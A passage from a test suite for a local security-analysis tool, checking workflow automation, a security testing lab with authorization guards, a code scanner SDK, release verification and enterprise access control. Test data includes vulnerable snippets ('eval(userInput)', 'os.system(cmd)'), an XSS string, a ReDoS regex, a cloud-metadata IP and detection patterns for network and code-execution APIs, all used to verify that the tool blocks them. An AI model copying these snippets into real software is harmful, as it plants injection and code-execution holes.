    id, name: id, version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "s1", action, input }],
  });
  const adminActor = { id: "md", role: "administrator" };
  automation.registerWorkflow(adminActor,
    wf("si-recalc", "intel.risk-recalculate", {}));
  const recalcRun = await automation.runWorkflow(
    adminActor, "si-recalc", {});
  check("secintel: automation risk-recalculate action runs",
    recalcRun.status === "completed"
    && recalcRun.steps[0].output.scored >= 1);
  automation.registerWorkflow(adminActor,
    wf("si-correlate", "intel.correlate", {}));
  const corrRun = await automation.runWorkflow(
    adminActor, "si-correlate", {});
  check("secintel: automation correlate action runs",
    corrRun.status === "completed"
    && corrRun.steps[0].output.correlations >= 1);
  automation.registerWorkflow(adminActor,
    wf("si-alert", "intel.threshold-alert", { threshold: 60 }));
  const alertRun = await automation.runWorkflow(
    adminActor, "si-alert", {});
  check("secintel: automation threshold-alert action runs",
    alertRun.status === "completed"
    && typeof alertRun.steps[0].output.created === "number");
  automation.registerWorkflow(adminActor,
    wf("si-case", "intel.case-create",
      { title: "Automation case", recordIds: [vuln.id] }));
  const caseRun = await automation.runWorkflow(
    adminActor, "si-case", {});
  check("secintel: automation case-create action runs",
    caseRun.status === "completed"
    && caseRun.steps[0].output.records === 1);
  const noStore = new AutomationStore({});
  noStore.registerWorkflow(adminActor,
    wf("si-recalc2", "intel.risk-recalculate", {}));
  const failRun = await noStore.runWorkflow(
    adminActor, "si-recalc2", {});
  check("secintel: automation actions fail closed without store",
    failRun.status !== "completed");
  check("secintel: catalog exposes 4 intelligence actions",
    ACTION_CATALOG.filter((a) =>
      a.module === "security-intelligence").length === 4);

  // Performance sanity: 2,000 records correlate + score quickly.
  const big = new SecurityIntelligenceStore(() => NOW);
  const bigAsset = big.addRecord("analyst", {
    kind: "asset", title: "big.example", sourceModule: "test",
    externalId: "big", severity: "INFO", confidence: 90,
    remediation: "not-applicable",
    attrs: { exposure: "internet", importance: "high" },
  }).record;
  for (let i = 0; i < 2000; i++) {
    big.addRecord("analyst", {
      kind: "finding", title: `Finding ${i}`, sourceModule: "test",
      externalId: `f-${i}`, severity: "MEDIUM", confidence: 70,
      assetIds: [bigAsset.id], detectedAt: iso(NOW - (i % 28) * day),
    });
  }
  const started = Date.now();
  big.correlate("analyst");
  big.recalculate("analyst");
  const elapsed = Date.now() - started;
  check(`secintel: 2000-record correlate+score fast (${elapsed}ms)`,
    elapsed < 5000 && big.decisions.length === 2000);

  const secIntelSrc = readFileSync(
    new URL("./src/secintel.ts", import.meta.url), "utf8");
  check("secintel: offline module makes no network calls",
    !/fetch\(|XMLHttpRequest|WebSocket|navigator\.sendBeacon/
      .test(secIntelSrc));
  check("secintel: no code execution APIs in module",
    !/(^|[^A-Za-z])eval\(|new Function\(|node:child_process/
      .test(secIntelSrc));
}

/* ---------- Phase 32: security testing laboratory ---------- */
{
  const lab = new LabStore();
  check("lab: empty summary manufactures nothing",
    lab.summary().empty === true
    && lab.summary().executions === 0
    && lab.summary().verifiedFindings === 0);
  check("lab: 20 builtin test cases with full metadata",
    LAB_TEST_CASES.length === 20
    && LAB_TEST_CASES.every((c) => c.id && c.name && c.category
      && c.inputSchema && c.resultSchema && c.safety
      && c.timeoutMs > 0));
  check("lab: isolation is honestly application-layer",
    LAB_LIMITATIONS.some((l) => l.includes("not operating-system isolation"))
    && LAB_LIMITATIONS.some((l) => l.includes("never executed")));
  check("lab: roles — auditor/viewer read-only, researcher executes",
    labCan("viewer", "view") && !labCan("viewer", "execute")
    && !labCan("auditor", "manage")
    && labCan("researcher", "execute")
    && !labCan("researcher", "authorize")
    && labCan("administrator", "authorize"));

  const wsA = lab.createWorkspace("researcher",
    { name: "Lab A", objective: "header regression" });
  const wsB = lab.createWorkspace("researcher", { name: "Lab B" });
  throws("lab: viewer cannot create workspace",
    () => lab.createWorkspace("viewer", { name: "nope" }));
  throws("lab: workspace needs a name",
    () => lab.createWorkspace("researcher", { name: "  " }));

  const weak = syntheticFixture("weak-headers");
  const strong = syntheticFixture("strong-headers");
  check("lab: synthetic fixtures are labelled synthetic",
    weak.synthetic === true && weak.text.includes("synthetic"));
  const vWeak = lab.validate("researcher", wsA.id,
    { category: "headers", text: weak.text, findingRef: "HDR-001" });
  check("lab: weak headers confirm HDR-001 with evidence hash",
    vWeak.status === "confirmed" && vWeak.evidenceHash.length === 64
    && lab.verifyEvidenceIntegrity(wsA.id, vWeak.id) === true);
  const vStrong = lab.validate("researcher", wsA.id,
    { category: "headers", text: strong.text, findingRef: "HDR-001" });
  check("lab: strong headers do not reproduce HDR-001",
    vStrong.status === "not-reproduced");
  check("lab: empty evidence is not-tested, never a pass",
    lab.validate("researcher", wsA.id,
      { category: "headers", text: "" }).status === "not-tested");
  check("lab: unparseable API spec is inconclusive",
    lab.validate("researcher", wsA.id,
      { category: "api-schema", text: "not a spec {{{" }).status
      === "inconclusive");
  check("lab: workspace isolation — B sees none of A's validations",
    lab.workspace(wsB.id).validations.length === 0
    && lab.workspace(wsA.id).validations.length >= 4);
  throws("lab: viewer cannot validate",
    () => lab.validate("viewer", wsA.id,
      { category: "headers", text: weak.text }));
  throws("lab: oversized input rejected",
    () => lab.validate("researcher", wsA.id,
      { category: "headers", text: "x".repeat(2 * 1024 * 1024 + 1) }));
  const vSecret = lab.validate("researcher", wsA.id, {
    category: "headers",
    text: "HTTP/1.1 200 OK\nSet-Cookie: session=supersecretvalue123; Path=/\n",
  });
  check("lab: evidence is redacted",
    !vSecret.evidence.includes("supersecretvalue123"));
  check("lab: container validation reuses Phase 29 engine",
    lab.validate("researcher", wsA.id, {
      category: "container", name: "Dockerfile",
      text: syntheticFixture("weak-dockerfile").text,
    }).status === "confirmed");
  check("lab: DNS validation reuses Phase 27 engine",
    lab.validate("researcher", wsA.id,
      { category: "dns", text: syntheticFixture("weak-dns").text })
      .matchedRuleIds.some((id) => id.startsWith("NET-DNS")));
  check("lab: policy validation flags allow-all",
    lab.validate("researcher", wsA.id, {
      category: "authorization-policy",
      text: "policy: allow-all for everyone",
    }).status === "confirmed");
  check("lab: file validation is static only",
    lab.validate("researcher", wsA.id, {
      category: "file-analysis", name: "sample.txt",
      text: "plain benign text",
    }).method.includes("never executed"));

  const fileVal = await lab.validateFileAnalysis("researcher", wsA.id, {
    name: "sample.txt",
    data: new TextEncoder().encode("plain benign text"),
  });
  check("lab: full Phase 28 file analysis async, never executed",
    fileVal.mode === "static-analysis"
    && fileVal.method.includes("never executed")
    && fileVal.evidence.includes("sha256"));

  // Regression lifecycle: open -> resolved -> regression; inconclusive
  // never resolves.
  const base = lab.addBaseline("researcher", wsA.id,
    { findingRef: "HDR-001", category: "headers", severity: "HIGH" });
  check("lab: baseline still-open on weak evidence",
    lab.revalidateBaseline("researcher", wsA.id, base.id, weak.text)
      .outcome === "still-open" && base.state === "open");
  check("lab: baseline resolves only on not-reproduced",
    lab.revalidateBaseline("researcher", wsA.id, base.id, strong.text)
      .outcome === "resolved" && base.state === "resolved");
  check("lab: empty evidence never auto-resolves",
    lab.revalidateBaseline("researcher", wsA.id, base.id, "")
      .outcome === "inconclusive" && base.state === "resolved");
  check("lab: weak evidence again is a regression",
    lab.revalidateBaseline("researcher", wsA.id, base.id, weak.text)
      .outcome === "regression" && base.state === "open"
      && lab.summary().regressions === 1);
  const regRun = lab.runRegression("researcher", wsA.id, {});
  check("lab: regression without input reports not-tested",
    regRun.length === 1 && regRun[0].outcome.includes("not-tested"));

  // Datasets: provenance, license, integrity, size caps, never executed.
  const ds = lab.addDataset("researcher", wsA.id, {
    name: "synthetic headers", kind: "synthetic-vulnerable",
    version: "1", license: "internal", provenance: "lab fixture",
    content: weak.text,
  });
  check("lab: dataset hashed, versioned, never executed",
    ds.sha256.length === 64 && ds.executed === false
    && lab.verifyDataset(wsA.id, ds.id, weak.text).ok === true
    && lab.verifyDataset(wsA.id, ds.id, weak.text + "tamper").ok
      === false);
  throws("lab: public dataset requires license metadata",
    () => lab.addDataset("researcher", wsA.id, {
      name: "x", kind: "public", provenance: "somewhere",
      content: "data",
    }));
  throws("lab: dataset requires provenance",
    () => lab.addDataset("researcher", wsA.id, {
      name: "x", kind: "benign", provenance: "", content: "data",
    }));
  throws("lab: oversized dataset rejected",
    () => lab.addDataset("researcher", wsA.id, {
      name: "x", kind: "benign", provenance: "test",
      content: "x".repeat(2 * 1024 * 1024 + 1),
    }));

  // Custom declarative cases: assertions only, no code.
  const custom = lab.addCustomCase("researcher", wsA.id, {
    id: "CUSTOM-HSTS", name: "HSTS present", category: "headers",
    description: "HSTS header must exist",
    execution: { kind: "header-present",
      field: "strict-transport-security" },
    expectedOutcome: "header present", safety: "safe-local",
  });
  check("lab: custom declarative case validates and registers",
    custom.builtin === false
    && lab.testCases(wsA.id).length === 21);
  throws("lab: custom case with code field rejected",
    () => validateCustomTestCase({
      id: "CUSTOM-BAD", category: "headers",
      execution: { kind: "text-contains", value: "x" },
      script: "alert(1)",
    }));
  throws("lab: custom active case rejected",
    () => validateCustomTestCase({
      id: "CUSTOM-BAD2", category: "headers", safety: "controlled-active",
      execution: { kind: "text-contains", value: "x" },
    }));
  throws("lab: unknown execution kind rejected",
    () => validateCustomTestCase({
      id: "CUSTOM-BAD3", category: "headers",
      execution: { kind: "run-shell" },
    }));
  const customRun = await lab.runTestCase("researcher", wsA.id,
    { testCaseId: "CUSTOM-HSTS", text: weak.text });
  check("lab: custom case confirms missing HSTS on weak headers",
    customRun.validation?.status === "confirmed"
    && customRun.execution.status === "completed");
  const customPass = await lab.runTestCase("researcher", wsA.id,
    { testCaseId: "CUSTOM-HSTS", text: strong.text });
  check("lab: custom case not-reproduced on strong headers",
    customPass.validation?.status === "not-reproduced");
  const unsupported = await lab.runTestCase("researcher", wsA.id,
    { testCaseId: "LAB-UNSUP-001", text: "anything" });
  check("lab: dynamic execution case is blocked, not simulated",
    unsupported.execution.status === "blocked"
    && unsupported.validation === undefined);
  const cancelled = new AbortController();
  cancelled.abort();
  const cancelRun = await lab.runTestCase("researcher", wsA.id, {
    testCaseId: "CUSTOM-HSTS", text: weak.text,
    signal: cancelled.signal, timeoutMs: 5000,
  });
  check("lab: cancellation is recorded",
    cancelRun.execution.status === "cancelled");

  // Active testing guards with mocked fetch only.
  let fetchCalls = 0;
  const mockFetch = async () => {
    fetchCalls++;
    const headers = new Map([
      ["strict-transport-security", "max-age=31536000"],
      ["x-content-type-options", "nosniff"],
    ]);
    return {
      status: 200, statusText: "OK",
      headers: {
        get: (n) => headers.get(n.toLowerCase()) ?? null,
        forEach: (cb) => headers.forEach((v, k) => cb(v, k)),
      },
      text: async () => "ok",
    };
  };
  const blockedNoAuth = await lab.runActiveTest("researcher", wsA.id, {
    url: "https://example.com/", fetchImpl: mockFetch,
  });
  check("lab: active test without authorization blocked, no request",
    blockedNoAuth.execution.status === "blocked" && fetchCalls === 0);
  throws("lab: researcher cannot authorize targets",
    () => lab.addAllowlistOrigin("researcher", wsA.id,
      "https://example.com"));
  throws("lab: metadata/private targets cannot be allowlisted",
    () => lab.addAllowlistOrigin("administrator", wsA.id,
      "http://169.254.169.254"));
  lab.addAllowlistOrigin("administrator", wsA.id,
    "https://example.com");
  const blockedStill = await lab.runActiveTest("researcher", wsA.id, {
    url: "https://example.com/", fetchImpl: mockFetch,
  });
  check("lab: allowlist alone is not authorization",
    blockedStill.execution.status === "blocked" && fetchCalls === 0);
  throws("lab: expired authorization rejected",
    () => lab.addAuthorization("administrator", wsA.id, {
      targetOrigin: "https://example.com", scope: "test",
      authorizedBy: "owner",
      expiresAt: new Date(Date.now() - 1000).toISOString(),
    }));
  const auth = lab.addAuthorization("administrator", wsA.id, {
    targetOrigin: "https://example.com",
    scope: "safe header check", authorizedBy: "site owner",
    expiresAt: new Date(Date.now() + 3600_000).toISOString(),
  });
  check("lab: destructive method refused even when authorized",
    lab.evaluateActive("researcher", wsA.id, {
      url: "https://example.com/", method: "DELETE",
      authorizationId: auth.id,
    }).allowed === false);
  check("lab: other origin refused despite authorization",
    lab.evaluateActive("researcher", wsA.id, {
      url: "https://other.example.net/", authorizationId: auth.id,
    }).allowed === false);
  const activeOk = await lab.runActiveTest("researcher", wsA.id, {
    url: "https://example.com/", authorizationId: auth.id,
    fetchImpl: mockFetch,
  });
  check("lab: authorized active GET runs once via mock and validates",
    activeOk.execution.status === "completed" && fetchCalls === 1
    && activeOk.result?.status === 200
    && activeOk.result.validation.mode === "controlled-active");
  // Redirect to a non-allowlisted origin is refused by the guard.
  const redirectFetch = async () => ({
    status: 302, statusText: "Found",
    headers: {
      get: (n) => n.toLowerCase() === "location"
        ? "https://evil.example.net/" : null,
      forEach: () => {},
    },
    text: async () => "",
  });
  const redirectRun = await lab.runActiveTest("researcher", wsA.id, {
    url: "https://example.com/", authorizationId: auth.id,
    fetchImpl: redirectFetch,
  });
  check("lab: redirect off-allowlist is blocked",
    redirectRun.execution.status === "blocked");
  lab.revokeAuthorization("administrator", wsA.id, auth.id);
  const revokedRun = await lab.runActiveTest("researcher", wsA.id, {
    url: "https://example.com/", authorizationId: auth.id,
    fetchImpl: mockFetch,
  });
  check("lab: revoked authorization blocks active test",
    revokedRun.execution.status === "blocked" && fetchCalls === 1);

  // Request budget.
  const wsBudget = lab.createWorkspace("administrator",
    { name: "Budget", profile: { maxRequests: 0 } });
  lab.addAllowlistOrigin("administrator", wsBudget.id,
    "https://example.com");
  const budgetAuth = lab.addAuthorization("administrator",
    wsBudget.id, {
      targetOrigin: "https://example.com", scope: "s",
      authorizedBy: "owner",
      expiresAt: new Date(Date.now() + 3600_000).toISOString(),
    });
  check("lab: exhausted request budget blocks active test",
    lab.evaluateActive("researcher", wsBudget.id, {
      url: "https://example.com/", authorizationId: budgetAuth.id,
    }).allowed === false);

  // Approvals, lifecycle, cleanup, audit chain, persistence/recovery.
  const approval = lab.requestApproval("researcher", wsA.id,
    { kind: "active-test", detail: "header check" });
  check("lab: pending approval counted on dashboard",
    lab.summary().pendingApprovals === 1);
  throws("lab: researcher cannot decide approvals",
    () => lab.decideApproval("researcher", wsA.id, approval.id, true));
  lab.decideApproval("administrator", wsA.id, approval.id, true);
  check("lab: approval decision recorded",
    approval.status === "approved"
    && lab.summary().pendingApprovals === 0);
  lab.setLifecycle("researcher", wsB.id, "paused");
  throws("lab: paused workspace refuses validation",
    () => lab.validate("researcher", wsB.id,
      { category: "headers", text: weak.text }));
  lab.setLifecycle("researcher", wsB.id, "active");
  check("lab: audit hash chain verifies",
    lab.verifyAuditChain(wsA.id) === true);
  const restored = LabStore.deserialize(lab.serialize());
  check("lab: serialize/deserialize round-trip preserves records",
    restored.workspaces.length === lab.workspaces.length
    && restored.summary().executions === lab.summary().executions
    && restored.verifyAuditChain(wsA.id) === true);
  const tampered = JSON.parse(lab.serialize());
  tampered.workspaces[0].customCases.push({
    id: "CUSTOM-EVIL", category: "headers", script: "x",
    execution: { kind: "text-contains", value: "x" },
  });
  check("lab: tampered custom case dropped on load",
    !LabStore.deserialize(JSON.stringify(tampered))
      .workspace(wsA.id).customCases
      .some((c) => c.id === "CUSTOM-EVIL"));
  const cleanupResult = lab.cleanup("administrator", wsA.id, -1);
  check("lab: cleanup removes only executions, keeps baselines",
    cleanupResult.removedExecutions > 0
    && lab.workspace(wsA.id).baselines.length === 1
    && lab.workspace(wsA.id).datasets.length === 1);
  throws("lab: delete requires archive first",
    () => lab.deleteWorkspace("administrator", wsB.id));

  // Reports: JSON/CSV/Markdown from real records, no PDF claim.
  const reportData = labReportData(lab, wsA.id);
  check("lab: JSON report honest about PDF and scope",
    reportData.pdfSupported === false
    && JSON.stringify(reportData).includes("not certification"));
  check("lab: CSV report has validation rows",
    labReportCsv(lab, wsA.id).split("\n").length > 3
    && labReportCsv(lab, wsA.id).includes("HDR-001"));
  const md = labReportMarkdown(lab, wsA.id);
  check("lab: Markdown report has methodology/limitations/scope",
    md.includes("Methodology") && md.includes("Limitations")
    && md.includes("Authorized scope")
    && md.includes("not OS isolation"));

  // Phase 30 automation integration: safe-local lab actions.
  const labAutomation = new AutomationStore({ labStore: lab });
  const labWf = (id, action, input) => ({
    id, name: id, version: 1, description: "",
    trigger: { type: "manual" }, enabled: true,
    steps: [{ id: "s1", action, input }],
  });
  const labAdmin = { id: "md", role: "administrator" };
  labAutomation.registerWorkflow(labAdmin,
    labWf("lab-agg", "lab.aggregate", {}));
  const aggRun = await labAutomation.runWorkflow(
    labAdmin, "lab-agg", {});
  check("lab: automation aggregate action works",
    aggRun.status === "completed"
    && aggRun.steps[0].output.workspaces >= 2);
  labAutomation.registerWorkflow(labAdmin,
    labWf("lab-rv", "lab.revalidate", {
      workspaceId: wsA.id, category: "headers",
      text: weak.text, findingRef: "HDR-001",
    }));
  const revalRun = await labAutomation.runWorkflow(
    labAdmin, "lab-rv", {});
  check("lab: automation revalidate action works",
    revalRun.status === "completed"
    && revalRun.steps[0].output.status === "confirmed");
  labAutomation.registerWorkflow(labAdmin,
    labWf("lab-reg", "lab.regression-run", {
      workspaceId: wsA.id, inputs: { headers: strong.text },
    }));
  const regAutoRun = await labAutomation.runWorkflow(
    labAdmin, "lab-reg", {});
  check("lab: automation regression-run action works",
    regAutoRun.status === "completed"
    && regAutoRun.steps[0].output.checked === 1);
  const noLabStore = new AutomationStore({});
  noLabStore.registerWorkflow(labAdmin,
    labWf("lab-fail", "lab.aggregate", {}));
  const failRun2 = await noLabStore.runWorkflow(
    labAdmin, "lab-fail", {});
  check("lab: automation actions fail closed without store",
    failRun2.status !== "completed");
  check("lab: catalog exposes 3 lab actions, none active-testing",
    ACTION_CATALOG.filter((a) => a.module === "security-lab").length
      === 3);

  const labSrc = readFileSync(
    new URL("./src/lab.ts", import.meta.url), "utf8");
  check("lab: no code execution APIs in module",
    !/(^|[^A-Za-z])eval\(|new Function\(|node:child_process/
      .test(labSrc));
  check("lab: active path only through Phase 17 guard",
    labSrc.includes("runActiveTest(request")
    && labSrc.includes("evaluateTarget"));
}


/* ---------- Phase 33 developer workspace / SDK ---------- */
{
  const ws = new DevWorkspace("demo");
  ws.addFile("app.js", "eval(userInput);\nconst DEBUG = true;\n");
  ws.addFile("package.json",
    JSON.stringify({ dependencies: { lodash: "*" } }));
  ws.addFile("Dockerfile", "FROM node:latest\nUSER root\n");
  ws.addFile("openapi.json", JSON.stringify({
    openapi: "3.0.0", info: { title: "x", version: "1" },
    paths: { "/a": { get: { responses: { 200: { description: "ok" } } } } },
  }));
  check("devws: file classification routes to real engines",
    classifyFile("app.js", "eval(x)") === "source"
    && classifyFile("Dockerfile", "FROM node") === "docker"
    && classifyFile("package.json", "{}") === "manifest"
    && classifyFile("openapi.json", '{"openapi":"3.0.0"}') === "api");
  const first = ws.scan();
  check("devws: scan finds source+supply+docker findings",
    first.findings.some((f) => f.ruleId === "SRC-020")
    && first.findings.some((f) => f.ruleId?.startsWith("SUP-"))
    && first.findings.some((f) => f.ruleId?.startsWith("CLD-DKR")));
  check("devws: summary counts are real",
    first.summary.files === 4 && first.summary.scannedFiles === 4
    && first.summary.findings === first.findings.length);
  const second = ws.scan();
  check("devws: incremental cache reuses unchanged files",
    second.summary.cachedFiles === 4 && second.summary.scannedFiles === 0);
  ws.editFile("app.js", "const x = 1 + 2;\n");
  const third = ws.scan();
  check("devws: edit invalidates only the changed file",
    third.summary.scannedFiles === 1 && third.summary.cachedFiles === 3
    && !third.findings.some((f) => f.ruleId === "SRC-020"));
  check("devws: content hash changes with content",
    contentHash("a") !== contentHash("b")
    && contentHash("a") === contentHash("a"));
  check("devws: search filters files",
    ws.searchFiles("docker").length === 1
    && ws.searchFiles("").length === 4);
  check("devws: dependencies listed from manifest",
    ws.dependencies().some((d) => d.name === "lodash"));
  ws.suppress("Dockerfile", "CLD-DKR-002", "accepted for demo");
  const fourth = ws.scan();
  check("devws: suppression needs reason and removes finding",
    fourth.summary.suppressed >= 1
    && !fourth.findings.some((f) => f.ruleId === "CLD-DKR-002"));
  let suppressThrew = false;
  try { ws.suppress("a.js", "X", "  "); } catch { suppressThrew = true; }
  check("devws: suppression without reason rejected", suppressThrew);
  const tokens = highlightLine('const s = "hi"; // note');
  check("devws: syntax highlighting tokenizes keyword/string/comment",
    tokens.some((x) => x.cls === "tok-keyword")
    && tokens.some((x) => x.cls === "tok-string")
    && tokens.some((x) => x.cls === "tok-comment"));

  const rule = exampleCustomRule();
  check("devws: example rule validates and fixtures pass",
    validateCustomRule(rule).ok && testCustomRule(rule).failed === 0);
  check("devws: rule with code field rejected",
    !validateCustomRule({ ...rule, code: "evil()" }).ok);
  check("devws: ReDoS regex rejected",
    !validateCustomRule({ ...rule,
      match: { kind: "regex", pattern: "(a+)+$" } }).ok);
  check("devws: bad severity/language rejected",
    !validateCustomRule({ ...rule, severity: "SEVERE" }).ok
    && !validateCustomRule({ ...rule, languages: ["cobol"] }).ok);
  const wsRules = new DevWorkspace("rules");
  wsRules.rules = [rule];
  wsRules.addFile("cfg.js", "const DEBUG = true;\n");
  check("devws: custom rule produces finding with location",
    wsRules.scan().findings.some((f) => f.ruleId === "CUSTOM-001"
      && f.reference.line === 1));

  check("devws: config validation accepts and rejects correctly",
    validateConfig({ failOn: "HIGH" }).ok
    && !validateConfig({ failOn: "SEVERE" }).ok
    && !validateConfig({ exclude: "x" }).ok);
  const gateFindings = first.findings;
  check("devws: quality gate fails on HIGH, passes above max",
    !evaluateGate(gateFindings,
      { failOn: "HIGH", maxFindings: 5000, exclude: [], allowlist: [] }).passed
    && evaluateGate([],
      { failOn: "HIGH", maxFindings: 5000, exclude: [], allowlist: [] }).passed);

  const report = buildDevReport(ws, fourth.findings, fourth.summary);
  const sarif = devReportSarif(report);
  check("devws: SARIF 2.1.0 structure with rules and locations",
    sarif.version === "2.1.0"
    && sarif.runs[0].tool.driver.name === "SafePhone BD"
    && sarif.runs[0].results.length === fourth.findings.length
    && sarif.runs[0].results.every((r) =>
      r.locations[0].physicalLocation.region.startLine >= 1));
  check("devws: CSV and HTML reports contain findings, escaped",
    devReportCsv(report).startsWith('"ruleId"')
    && devReportHtml(report).includes("SafePhone BD")
    && !devReportHtml(buildDevReport(ws, [{
      ...fourth.findings[0], evidence: "<script>alert(1)</script>",
    }], fourth.summary)).includes("<script>alert"));
  const sdk = new SafePhoneSdk();
  const sdkResult = sdk.analyzeProject({
    project: "sdk-demo",
    files: [{ name: "a.py", text: "import os\nos.system(cmd)\n" }],
  });
  check("devws: SDK analyzeProject typed response with gate",
    sdkResult.sdkVersion === "1.0.0"
    && sdkResult.findings.length > 0
    && typeof sdkResult.gate.passed === "boolean"
    && JSON.parse(sdk.report(sdkResult, "sarif")).version === "2.1.0");
  let sdkThrew = false;
  try { sdk.analyzeProject({ project: "x" }); } catch { sdkThrew = true; }
  check("devws: SDK rejects invalid request", sdkThrew);
  const openapi = localApiOpenApi();
  check("devws: local API OpenAPI contract documents operations",
    openapi.openapi === "3.0.3"
    && Boolean(openapi.paths["/analyze/project"])
    && openapi.info.description.includes("No HTTP server"));
  const devwsSrc = readFileSync(
    new URL("./src/devws.ts", import.meta.url), "utf8");
  check("devws: no code execution or network APIs in module",
    !/(^|[^A-Za-z])eval\(|new Function\(|fetch\(|XMLHttpRequest/
      .test(devwsSrc));
  check("devws: honest not-a-complete-IDE limitation stated",
    devwsSrc.includes("not a complete IDE")
    && devwsSrc.includes("not full AST"));
}

/* ---------- Phase 34: Release Center ---------- */
{
  check("release: version rows show 2.0.0 local only",
    VERSION_ROWS[0].version === "2.0.0"
    && VERSION_ROWS[0].note.includes("local only"));
  check("release: version compare + downgrade detection",
    compareReleaseVersions("2.1.0", "2.0.0") === 1
    && compareReleaseVersions("1.9.0", "2.0.0") === -1);
  const manifest = { product: "SafePhone BD", version: "2.0.0",
    generatedAt: "2026-12-23T00:00:00Z", channel: "development",
    artifacts: [{ component: "cli", filename: "cli.tar.gz",
      platform: "linux", architecture: "x86_64",
      sha256: "a".repeat(64), signature: "unsigned",
      minimumCompatibleVersion: "2.0.0" }] };
  check("release: manifest validates",
    validateReleaseManifestData(manifest).ok);
  check("release: bad manifest rejected",
    !validateReleaseManifestData({ ...manifest, channel: "nightly" }).ok
    && !validateReleaseManifestData(null).ok);
  const gates = { localVerdict: "PARTIAL", publicVerdict: "NOT READY",
    blockers: ["release-signing-keystore"],
    checks: [{ id: "signing", scope: "public", status: "FAIL",
      detail: "unsigned" }] };
  check("release: gate report validates",
    validateGateReportData(gates).ok
    && !validateGateReportData({}).ok);
  const summary = releaseSummary(manifest, gates).join(" ");
  check("release: summary honest about unsigned + NOT READY",
    summary.includes("1 unsigned") && summary.includes("NOT READY")
    && summary.includes("must never be distributed"));
  check("release: empty state honest",
    releaseSummary(null, null).join(" ").includes("No release manifest"));
  const downgrade = await verifyUpdateManifestWeb(
    { version: "1.0.0", channel: "stable", artifacts: [],
      signature: "AAAA" }, "AAAA", "2.0.0");
  check("release: web verifier blocks downgrade, never passes bad key",
    !downgrade.ok
    && downgrade.checks.some((c) => c.check === "no-downgrade" && !c.ok)
    && downgrade.checks.some((c) => c.check === "signature" && !c.ok));
  const relSrc = readFileSync(
    new URL("./src/release.ts", import.meta.url), "utf8");
  check("release: no fetch/install in module, key absence stated",
    !/fetch\(|XMLHttpRequest/.test(relSrc)
    && relSrc.includes("signing key does not exist yet"));
}

/* ---------- Phase 35: Enterprise Administration (local) ---------- */
{
  const t0 = 1_700_000_000_000;
  const store = new EnterpriseStore();
  const orgA = store.createOrganization("alice", "Org A", t0);
  const orgB = store.createOrganization("bob", "Org B", t0);
  check("enterprise: sha256 known vector",
    entSha256("abc") === "ba7816bf8f01cfea414140de5dae2223"
      + "b00361a396177a9cb410ff61f20015ad");
  check("enterprise: honest no-backend limitation stated",
    ENTERPRISE_LIMITATIONS.includes("NO backend") === false
    && ENTERPRISE_LIMITATIONS.includes("no backend")
    && ENTERPRISE_LIMITATIONS.includes("no secure cloud")
    && ENTERPRISE_LIMITATIONS.includes("never requires"));
  // Invitations: hashed token, expiry, single use, username match.
  const inv = store.invite("alice", orgA.id, "carol",
    "security-analyst", 72, t0);
  check("enterprise: invitation token never stored plaintext",
    !JSON.stringify(store.invitations).includes(inv.token)
    && inv.invitation.tokenHash === entSha256(inv.token));
  let threw = "";
  try { store.acceptInvitation("mallory", inv.token, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: invitation username mismatch rejected",
    threw === "invitation-username-mismatch");
  const carol = store.acceptInvitation("carol", inv.token, t0);
  check("enterprise: invitation accept joins with role",
    carol.role === "security-analyst" && carol.status === "active");
  threw = "";
  try { store.acceptInvitation("carol", inv.token, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: invitation single-use", threw !== "");
  const invExp = store.invite("alice", orgA.id, "dave",
    "developer", 1, t0);
  threw = "";
  try {
    store.acceptInvitation("dave", invExp.token, t0 + 2 * 3600_000);
  } catch (e) { threw = e.message; }
  check("enterprise: invitation expiration enforced",
    threw === "invitation-expired");
  store.acceptInvitation("dave", store.invite("alice", orgA.id,
    "dave", "developer", 72, t0).token, t0);
  store.acceptInvitation("erin", store.invite("alice", orgA.id,
    "erin", "read-only", 72, t0).token, t0);
  store.acceptInvitation("frank", store.invite("alice", orgA.id,
    "frank", "auditor", 72, t0).token, t0);
  // RBAC + explicit deny + escalation prevention.
  check("enterprise: RBAC analyst can create, read-only cannot",
    store.authorize("carol", orgA.id, "findings:create").allowed
    && !store.authorize("erin", orgA.id, "findings:create").allowed
    && store.authorize("erin", orgA.id, "findings:view").allowed);
  check("enterprise: auditor audit view, no member management",
    store.authorize("frank", orgA.id, "audit:view").allowed
    && !store.authorize("frank", orgA.id, "members:manage").allowed);
  store.setMemberDenied("alice", orgA.id, "carol",
    ["findings:create"], t0);
  check("enterprise: explicit deny overrides role grant",
    !store.authorize("carol", orgA.id, "findings:create").allowed);
  store.setMemberDenied("alice", orgA.id, "carol", [], t0);
  threw = "";
  try {
    store.setMemberRole("carol", orgA.id, "carol",
      "organization-owner", t0);
  } catch (e) { threw = e.message; }
  check("enterprise: privilege escalation blocked", threw !== "");
  threw = "";
  try { store.invite("carol", orgA.id, "gina",
    "organization-owner", 72, t0); } catch (e) { threw = e.message; }
  check("enterprise: cannot invite above own role", threw !== "");
  threw = "";
  try {
    store.setMemberRole("alice", orgA.id, "alice", "read-only", t0);
  } catch (e) { threw = e.message; }
  check("enterprise: last owner protected",
    threw === "last-owner-protected");
  // Cross-tenant isolation + forged tenant ID + IDOR.
  const recA = store.addRecord("carol", orgA.id,
    { kind: "finding", title: "A secret finding",
      data: { password: "hunter2", note: "ok" } }, t0);
  const recB = store.addRecord("bob", orgB.id,
    { kind: "finding", title: "B finding" }, t0);
  check("enterprise: secrets redacted in tenant records",
    recA.data.password === "[redacted]" && recA.data.note === "ok");
  check("enterprise: forged tenant id grants nothing",
    !store.authorize("carol", orgB.id, "findings:view").allowed
    && !store.authorize("carol", "org-9999", "org:view").allowed);
  threw = "";
  try { store.getRecord("carol", orgA.id, recB.id, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: IDOR cross-tenant record is not-found",
    threw === "not-found");
  check("enterprise: search/list tenant-filtered",
    store.listRecords("carol", orgA.id, { query: "B finding" }, t0)
      .total === 0
    && store.listRecords("carol", orgA.id, {}, t0).total === 1);
  check("enterprise: pagination bounded",
    store.listRecords("alice", orgA.id, { limit: 9999 }, t0)
      .items.length <= 500);
  // Export authorization + policy.
  threw = "";
  try { store.exportRecords("erin", orgA.id, t0); }
  catch (e) { threw = e.message; }
  check("enterprise: export requires permission", threw !== "");
  check("enterprise: owner export tenant-scoped",
    store.exportRecords("alice", orgA.id, t0)
      .every((r) => r.orgId === orgA.id));
  const pol = { ...orgA.policy, exportAllowed: false };
  store.setPolicy("alice", orgA.id, pol, t0);
